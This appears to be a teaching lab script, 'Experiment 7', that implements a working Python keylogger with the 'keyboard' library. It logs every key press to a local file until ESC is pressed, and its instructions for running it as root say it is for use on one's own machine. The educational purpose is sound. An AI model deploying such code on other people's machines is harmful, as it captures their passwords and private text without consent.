#!/usr/bin/env python3
import keyboard   # different library from pynput

LOG_FILE = "keystrokes.log"

def on_key(event):
    with open(LOG_FILE, "a") as f:
        f.write(event.name + " ")

keyboard.on_press(on_key)
print("Logging... press ESC to stop")
keyboard.wait("esc")   # blocks here until ESC is pressed
print("Stopped.")


# =============================================================================
# EXPERIMENT 7 - KEYLOGGER (Method B: keyboard library)   [instructions below]
# =============================================================================
# Use on WAYLAND, or whenever Method A creates no log file. Works on X11 too.
# Needs ROOT (reads /dev/input). Educational use on your OWN machine only.
#
# INSTRUCTIONS
#   1. pip install keyboard
#   2. Run as ROOT. In a venv, plain "sudo python3" uses the SYSTEM python
#      (no module), so point sudo at the venv python:
#          cd ~/key
#          sudo .venv/bin/python experiment7_keylogger_keyboard.py
#      (alt: sudo pip install keyboard --break-system-packages
#            then: sudo python3 experiment7_keylogger_keyboard.py)
#   3. type, press ESC to stop
#   4. cat keystrokes.log
# =============================================================================
